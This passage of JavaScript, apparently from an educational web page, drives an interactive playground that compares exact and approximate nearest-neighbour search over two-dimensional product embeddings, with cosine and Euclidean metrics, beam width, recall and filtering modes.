      '<p class="play-msg">Each dot is a product\'s embedding squeezed into two dimensions (real embeddings have hundreds or thousands). Click anywhere on the map to place your own query. <strong>Cosine</strong> compares directions from the centre, so a point far out along the same direction counts as just as similar; <strong>Euclidean</strong> compares positions. <strong>Approximate</strong> search starts at an entry point, hops through a sparse upper layer, then walks a graph of near neighbours, comparing far fewer products and sometimes missing one: raise the beam width (it is never smaller than k) to trade speed for recall, and try Euclidean distance with k = 5 to see more misses. Filtering after the search can return fewer than k results; filtering during it keeps k but visits more of the graph.</p>');
    var f = function (n) { return $('[data-f=' + n + ']', box); };
    f('metric').value = opt(box, 'metric', 'cosine') === 'l2' ? 'l2' : 'cosine';
    f('k').value = String(Math.max(1, Math.min(8, parseInt(opt(box, 'k', '3'), 10) || 3)));
    if (!f('k').value) f('k').value = '3';
    f('ef').value = '3';
    function ann(dist, efUse, filt) {
      var G = graph(f('metric').value), seen = {}, compared = 0, parent = {}, hopsTop = [], expanded = [];
      function d(i) { if (!(i in seen)) { seen[i] = dist(q, P[i]); compared++; } return seen[i]; }
      var cur = ENTRY; d(cur);
      for (;;) {
        var best = cur;
        G.g1[cur].forEach(function (nb) { if (d(nb) < d(best)) best = nb; });
        if (best === cur) break;
        hopsTop.push([cur, best]); cur = best;
      }
      var topCompared = compared, cand = [cur], res = [], visited = {};
      visited[cur] = true;
      if (!filt || filt(cur)) res.push(cur);
      function worst() { return res.length >= efUse ? seen[res[res.length - 1]] : Infinity; }
      while (cand.length) {
        cand.sort(function (a, b) { return seen[a] - seen[b]; });
        var c = cand.shift();
        if (seen[c] > worst()) break;
        expanded.push(c);
        G.g0[c].forEach(function (nb) {
          if (visited[nb]) return;
          visited[nb] = true;
          var dn = d(nb);
          if (dn < worst()) {
            parent[nb] = c; cand.push(nb);
            if (!filt || filt(nb)) {
              res.push(nb); res.sort(function (a, b) { return seen[a] - seen[b]; });
              if (res.length > efUse) res.pop();
            }
          }
        });
      }
      return { res: res, seen: seen, compared: compared, topCompared: topCompared, hopsTop: hopsTop, expanded: expanded, parent: parent };
    }
    function run() {
      var metric = f('metric').value, k = parseInt(f('k').value, 10) || 3, mode = f('mode').value,
        ef = parseInt(f('ef').value, 10) || 3, cat = f('cat').value, fmode = f('fmode').value;
      f('ef').disabled = mode !== 'ann';
      var dist = metric === 'l2' ? l2 : cosd;
      function match(i) { return cat === 'all' || P[i].cat === cat; }
      var dq = P.map(function (p, i) { return [i, dist(q, p)]; }).sort(function (a, b) { return a[1] - b[1]; });
      var D = {}; dq.forEach(function (r) { D[r[0]] = r[1]; });
      var truth = dq.filter(function (r) { return match(r[0]); }).slice(0, k).map(function (r) { return r[0]; });
      var result = [], dropped = [], compared = N, seenSet = null, info = null, filtered = cat !== 'all';
      if (mode === 'exact') {
        if (filtered && fmode === 'post') {
          var topk = dq.slice(0, k).map(function (r) { return r[0]; });
          result = topk.filter(match); dropped = topk.filter(function (i) { return !match(i); });
        } else {
          result = truth.slice();
          if (filtered) compared = P.filter(function (p, i) { return match(i); }).length;
        }
      } else {
        info = ann(dist, Math.max(k, ef), filtered && fmode === 'pre' ? match : null);
        var annTop = info.res.slice(0, k);
        if (filtered && fmode === 'post') { result = annTop.filter(match); dropped = annTop.filter(function (i) { return !match(i); }); }
        else result = annTop;
        compared = info.compared; seenSet = info.seen;
      }
      var found = result.filter(function (i) { return truth.indexOf(i) >= 0; }).length;
      /* picture */
      var svg = '<path class="dv-axis" d="M10 ' + MID + ' H' + (S - 10) + ' M' + MID + ' 10 V' + (S - 10) + '"/>';
      if (info) {
        var G = graph(metric);
        Object.keys(G.g0).forEach(function (i) {
          G.g0[i].forEach(function (j) { if (+j > +i) svg += '<path class="dv-edge" d="M' + sx(P[i].x) + ' ' + sy(P[i].y) + ' L' + sx(P[j].x) + ' ' + sy(P[j].y) + '"/>'; });
        });
      }
      if (result.length) {
        if (metric === 'cosine') {
          var qa = Math.atan2(q.y, q.x), spread = 0.035;
          result.forEach(function (i) {
            var da = Math.abs(Math.atan2(P[i].y, P[i].x) - qa);
            if (da > Math.PI) da = 2 * Math.PI - da;
            spread = Math.max(spread, da);
          });
          var pts = [];
          for (var s = 0; s <= 16; s++) { var a = qa - spread + (2 * spread) * s / 16; pts.push(sx(Math.cos(a) * 1.08) + ' ' + sy(Math.sin(a) * 1.08)); }
          svg += '<path class="dv-cone" d="M' + MID + ' ' + MID + ' L' + pts.join(' L') + ' Z"/>';
        } else {
          svg += '<circle class="dv-cone" cx="' + sx(q.x) + '" cy="' + sy(q.y) + '" r="' + (D[result[result.length - 1]] * SC).toFixed(1) + '"/>';
        }
      }
      if (metric === 'cosine') {
        var nq = Math.sqrt(q.x * q.x + q.y * q.y) || 1;
        svg += '<path class="dv-link" d="M' + MID + ' ' + MID + ' L' + sx(q.x / nq * 1.08) + ' ' + sy(q.y / nq * 1.08) + '"/>';
      }
      result.forEach(function (i) { svg += '<path class="dv-link" d="M' + sx(q.x) + ' ' + sy(q.y) + ' L' + sx(P[i].x) + ' ' + sy(P[i].y) + '"/>'; });
      if (info) {
        info.hopsTop.forEach(function (h) { svg += '<path class="dv-hop" stroke-dasharray="5 3" d="M' + sx(P[h[0]].x) + ' ' + sy(P[h[0]].y) + ' L' + sx(P[h[1]].x) + ' ' + sy(P[h[1]].y) + '"/>'; });
        info.expanded.forEach(function (c) {
          var p0 = info.parent[c];
          if (p0 != null) svg += '<path class="dv-hop" d="M' + sx(P[p0].x) + ' ' + sy(P[p0].y) + ' L' + sx(P[c].x) + ' ' + sy(P[c].y) + '"/>';
        });
      }
      P.forEach(function (p, i) {
        var cls = 'dv-pt';
        if (filtered && !match(i)) cls += ' is-out';
        if (seenSet ? (i in seenSet) : (mode === 'exact' && (!filtered || fmode === 'post' || match(i)))) cls += ' is-seen';
        if (result.indexOf(i) >= 0) cls += ' is-hit';
        svg += '<circle class="' + cls + '" cx="' + sx(p.x) + '" cy="' + sy(p.y) + '" r="' + (i === ENTRY && info ? 6 : 5) + '" style="fill:' + CATS[p.cat][1] + '"><title>' + esc(p.name) + ' (' + CATS[p.cat][0] + ')</title></circle>';
      });
      var used = [];
      result.concat(dropped).forEach(function (i) {
        var x = MID + P[i].x * SC, y = MID - P[i].y * SC + 3, right = x < 225;
        while (used.some(function (u) { return Math.abs(u - y) < 10; })) y += 10;
        used.push(y);
        svg += '<text class="dv-l" x="' + (right ? x + 8 : x - 8).toFixed(1) + '" y="' + y.toFixed(1) + '"' + (right ? '' : ' text-anchor="end"') + '>' + esc(P[i].name) + '</text>';
      });
      if (info) svg += '<text class="dv-l" x="' + (MID + P[ENTRY].x * SC + 8).toFixed(1) + '" y="' + (MID - P[ENTRY].y * SC - 7).toFixed(1) + '">entry</text>';
      svg += '<circle class="dv-q" cx="' + sx(q.x) + '" cy="' + sy(q.y) + '" r="6"/>';
      $('[data-o=pic]', box).innerHTML = svg;
      /* results */
      $('[data-o=qname]', box).textContent = qname;
      function score(i) { return metric === 'cosine' ? 'cos ' + (1 - D[i]).toFixed(3) : 'dist ' + D[i].toFixed(3); }
      var hits = result.map(function (i) {
        return '<li><strong>' + esc(P[i].name) + '</strong> <span class="sc">' + score(i) + '</span> <span class="play-hint">' + CATS[P[i].cat][0] + (truth.indexOf(i) < 0 ? ', not in the true top ' + k : '') + '</span></li>';
      });
      dropped.forEach(function (i) { hits.push('<li class="miss">Removed by the filter: ' + esc(P[i].name) + ' (' + CATS[P[i].cat][0] + ')</li>'); });
      $('[data-o=hits]', box).innerHTML = hits.join('') || '<li class="miss">No results</li>';
      var res = $('[data-o=res]', box), catName = filtered ? CATS[cat][0].toLowerCase() : '', msg;
      if (mode === 'exact') {
        if (filtered && fmode === 'post') msg = 'Exact search took the top ' + k + ' of all ' + N + ' products, then the filter removed ' + dropped.length + ': <strong>' + result.length + ' of ' + k + '</strong> results came back.';
        else if (filtered) msg = 'Exact search compared the query with the ' + compared + ' ' + catName + ' products only and returned the true top ' + truth.length + '.';
        else msg = 'Exact search compared the query with all <strong>' + N + '</strong> products and returned the true top ' + k + '. That is a full scan: fine for thousands of rows, too slow for millions.';
      } else {
        msg = 'The search hopped ' + info.hopsTop.length + ' time' + (info.hopsTop.length === 1 ? '' : 's') + ' on the upper layer, then walked the bottom layer, comparing the query with <strong>' + compared + ' of ' + N + '</strong> products (' + Math.round(compared / N * 100) + '%). ';
        if (filtered && fmode === 'post') msg += 'The filter then removed ' + dropped.length + ', leaving ' + result.length + ' of ' + k + '. ';
        msg += 'It found <strong>' + found + ' of the true top ' + truth.length + '</strong> (recall ' + (truth.length ? Math.round(found / truth.length * 100) : 100) + '%).';
      }
      res.className = 'play-result ' + (found === truth.length && result.length === truth.length ? 'ok' : 'bad');
      res.innerHTML = msg;
    }
    $all('[data-f]', box).forEach(function (el) { el.addEventListener('change', run); });
    $all('[data-q]', box).forEach(function (b) {
      b.addEventListener('click', function () { var s = QS[+b.getAttribute('data-q')]; q = { x: s[1], y: s[2] }; qname = s[0]; run(); });
    });
    $('[data-o=pic]', box).addEventListener('click', function (e) {
      var svgEl = e.currentTarget, r = svgEl.getBoundingClientRect();
      if (!r.width) return;
      var x = ((e.clientX - r.left) / r.width * S - MID) / SC, y = (MID - (e.clientY - r.top) / r.height * S) / SC;
      if (Math.abs(x) < 0.02 && Math.abs(y) < 0.02) x = 0.02;
      q = { x: Math.max(-1.1, Math.min(1.1, x)), y: Math.max(-1.1, Math.min(1.1, y)) };
      qname = 'your point (' + q.x.toFixed(2) + ', ' + q.y.toFixed(2) + ')';
      run();
    });
    run();
  };

  /* ---------- boot ---------- */
  Array.prototype.forEach.call(document.querySelectorAll('.play[data-play]'), function (box) {
    var fn = PLAY[box.getAttribute('data-play')];
    if (!fn || box.classList.contains('is-ready')) return;
    try { fn(box); } catch (e) {
      box.innerHTML = '<p class="play-msg bad">This playground could not start in this browser: ' + esc(e.message) + '</p>';
    }
  });
})();
